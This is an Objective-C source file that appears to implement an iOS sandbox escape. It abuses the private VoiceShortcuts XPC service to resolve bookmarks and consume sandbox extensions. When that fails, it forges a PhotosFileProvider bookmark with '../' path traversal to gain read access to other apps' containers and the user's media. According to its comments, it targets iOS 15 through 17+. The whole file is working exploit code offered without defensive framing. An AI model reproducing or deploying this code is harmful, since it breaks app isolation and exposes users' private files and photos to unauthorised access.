#include <dlfcn.h>
#include <stdio.h>
#include <sys/stat.h>
#include <unistd.h>
#include <libkern/OSByteOrder.h>

#import "blob_swap.h"
#import "bookmark.h"

@class FPSandboxingURLWrapper;

@protocol bs_voice_shortcuts <NSObject>
- (void)resolveBookmarkData:(NSData *)data completion:(void (^)(FPSandboxingURLWrapper *, NSData *, NSError *))reply;
@end

static NSXPCConnection *g_conn;
static id<bs_voice_shortcuts> g_proxy;
static NSData *g_carrier;
static BOOL g_interrupted = NO;

void bs_set_carrier(NSData *bookmark) {
    g_carrier = [bookmark copy];
}

BOOL bs_connection_interrupted(void) {
    return g_interrupted;
}

static bool bs_connect(void) {
    if (g_proxy) return true;
    g_interrupted = NO;

    dlopen("/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts", RTLD_NOW);
    Protocol *protocol = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
    if (!protocol) return false;

    #pragma clang diagnostic push
    #pragma clang diagnostic ignored "-Warc-performSelector-leaks"
    g_conn = [[NSXPCConnection alloc] performSelector:NSSelectorFromString(@"initWithMachServiceName:options:") withObject:@"com.apple.siri.VoiceShortcuts.xpc" withObject:nil];
    #pragma clang diagnostic pop

    if (!g_conn) return false;

    g_conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:protocol];
    g_conn.invalidationHandler = ^{ g_interrupted = YES; printf("(bs) xpc conn invalidated\n"); };
    g_conn.interruptionHandler = ^{ g_interrupted = YES; printf("(bs) xpc conn interrupted\n"); };

    [g_conn resume];
    g_proxy = [g_conn remoteObjectProxyWithErrorHandler:^(NSError *e) {
        printf("(bs) xpc error: %s (%ld)\n", e.domain.UTF8String, (long)e.code);
    }];

    return true;
}

static uint32_t read32(NSData *d, NSUInteger off, BOOL *ok) {
    if (off + 4 > d.length) { *ok = NO; return 0; }
    uint32_t v;
    [d getBytes:&v range:NSMakeRange(off, 4)];
    return OSSwapLittleToHostInt32(v);
}

static uint32_t key_off(NSData *d, NSUInteger header, uint32_t wanted) {
    BOOL ok = true;
    uint32_t toc = read32(d, header, &ok);
    for (int chain = 0; toc && ok && chain < 8; chain++) {
        NSUInteger base = header + toc;
        uint32_t count = read32(d, base + 16, &ok);
        uint32_t next = read32(d, base + 12, &ok);
        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = base + 20 + i * 12;
            uint32_t key = read32(d, e, &ok), off = read32(d, e + 4, &ok);
            if (!ok) break;
            if (key == wanted) return off;
        }
        toc = next;
    }
    return UINT32_MAX;
}

static bool resolve_carrier(NSString **blob) {
    if (!g_carrier.length) return false;

    BOOL ok = true;
    uint32_t header = read32(g_carrier, 12, &ok);
    uint32_t offset = key_off(g_carrier, header, 0x2070);
    if (!ok || offset == UINT32_MAX) return false;

    NSUInteger base = header + offset;
    uint32_t len = read32(g_carrier, base, &ok);
    if (!ok || base + 8 + len > g_carrier.length) return false;

    NSString *id_str = [[NSString alloc] initWithBytes:(const uint8_t *)g_carrier.bytes + base + 8 length:len encoding:NSUTF8StringEncoding];
    NSArray *parts = [id_str componentsSeparatedByString:@"/"];
    if (parts.count < 4) return false;

    if (blob) *blob = parts[1];
    return true;
}

/// Resolve a bookmark and consume its sandbox extension.
/// Returns true if the target became readable.
static bool resolve_and_consume(NSData *bookmark, NSString *target) {
    __block FPSandboxingURLWrapper *wrapper;
    __block NSError *reply_err;
    dispatch_semaphore_t sema = dispatch_semaphore_create(0);

    [g_proxy resolveBookmarkData:bookmark completion:^(FPSandboxingURLWrapper *w, NSData *unused, NSError *e) {
        wrapper = w;
        reply_err = e;
        dispatch_semaphore_signal(sema);
    }];

    if (dispatch_semaphore_wait(sema, dispatch_time(DISPATCH_TIME_NOW, 8 * NSEC_PER_SEC))) {
        printf("(bs) resolve timed out\n");
        return false;
    }

    if (!wrapper) {
        printf("(bs) resolve returned no wrapper: %s\n", reply_err.localizedDescription.UTF8String);
        return false;
    }

    NSString *resolved;
    NSData *scope;
    id wrapper_obj = wrapper;

    @try {
        resolved = [[wrapper_obj valueForKey:@"url"] path];
        scope = [wrapper_obj valueForKey:@"scope"];
    } @catch (NSException *x) {
        printf("(bs) wrapper inspection failed: %s\n", x.reason.UTF8String);
        return false;
    }

    printf("(bs) wrapper url=%s scope=%lu\n",
           (resolved ?: @"(nil)").UTF8String, (unsigned long)scope.length);

    if (scope.length) {
        NSMutableData *token = [scope mutableCopy];
        uint8_t nul = 0;
        [token appendBytes:&nul length:1];
        sandbox_extension_consume(token.bytes);
    }

    int after = access(target.fileSystemRepresentation, R_OK);
    printf("(bs) target=%s resolved=%s readable=%s\n",
           target.UTF8String, (resolved ?: @"?").UTF8String, after == 0 ? "true" : "false");
    return after == 0;
}

/// Try the direct approach: bookmark the target path and resolve through
/// VoiceShortcuts. On iOS 15-16 this works without any forge because the
/// access specifier check was missing. On iOS 17+ the daemon mostly denies
/// direct bookmarks for protected paths, requiring the PhotosFileProvider forge.
static bool try_direct_grant(NSString *target) {
    NSError *err = nil;
    NSURL *url = [NSURL fileURLWithPath:target];
    NSData *bookmark = [url bookmarkDataWithOptions:0
                     includingResourceValuesForKeys:nil
                                      relativeToURL:nil
                                              error:&err];
    if (!bookmark.length) {
        printf("(bs) direct: bookmark failed: %s\n", err.localizedDescription.UTF8String);
        return false;
    }

    printf("(bs) direct: bookmark built (%lu bytes), resolving...\n", (unsigned long)bookmark.length);
    return resolve_and_consume(bookmark, target);
}

/// Try the PhotosFileProvider path traversal forge. This works on iOS 17+
/// by impersonating the Photos provider with a relative traversal path.
static bool try_forge_grant(NSString *target) {
    NSString *media = @"/private/var/mobile/Media";
    NSString *containers = @"/private/var/mobile/Containers";
    NSString *relative;

    if ([target isEqualToString:media] || [target hasPrefix:[media stringByAppendingString:@"/"]]) {
        NSString *suffix = target.length > media.length ? [target substringFromIndex:media.length] : @"";
        relative = [@"../../../../../Media" stringByAppendingString:suffix];
    } else if ([target hasPrefix:[containers stringByAppendingString:@"/"]]) {
        relative = [@"../../../../" stringByAppendingString:[target substringFromIndex:containers.length + 1]];
    } else if ([target isEqualToString:containers]) {
        relative = @"../../../../Containers";
    } else {
        printf("(bs) forge: target outside Media/Containers — not forgeable\n");
        return false;
    }

    NSString *blob;
    if (!resolve_carrier(&blob)) {
        printf("(bs) forge: carrier not configured\n");
        return false;
    }

    NSString *fpid = [NSString stringWithFormat:@"fp:/%@/com.apple.mobileslideshow.PhotosFileProvider//%@", blob, relative];
    printf("(bs) forge: fpid=%s\n", fpid.UTF8String);

    uint8_t *forged_bytes = NULL;
    size_t forged_len = 0;
    if (!bm_replace_fpid(g_carrier.bytes, g_carrier.length, fpid.UTF8String, &forged_bytes, &forged_len)) {
        printf("(bs) forge: bm_replace_fpid failed\n");
        return false;
    }

    NSData *forged = [NSData dataWithBytes:forged_bytes length:forged_len];
    free(forged_bytes);

    return resolve_and_consume(forged, target);
}

void bs_grant(const char *target_cstr) {
    NSString *target = target_cstr ? [NSString stringWithUTF8String:target_cstr] : nil;
    if (!target.length) target = @"/private/var/mobile/Containers/Data/Application";

    if (!bs_connect()) {
        printf("(bs) failed to connect to VoiceShortcuts\n");
        return;
    }

    int before = access(target.fileSystemRepresentation, R_OK);
    if (before == 0) {
        printf("(bs) target already readable: %s\n", target.UTF8String);
        return;
    }
    printf("(bs) target=%s before readable=%s\n",
           target.UTF8String, before == 0 ? "true" : "false");

    // Strategy 1: direct bookmark resolution (works on iOS 15-16)
    if (try_direct_grant(target)) {
        printf("(bs) direct grant succeeded\n");
        return;
    }

    // Strategy 2: PhotosFileProvider path traversal forge (works on iOS 17+)
    printf("(bs) direct grant failed, trying forge...\n");
    if (try_forge_grant(target)) {
        printf("(bs) forge grant succeeded\n");
        return;
    }

    printf("(bs) all grant strategies failed for %s\n", target.UTF8String);
}
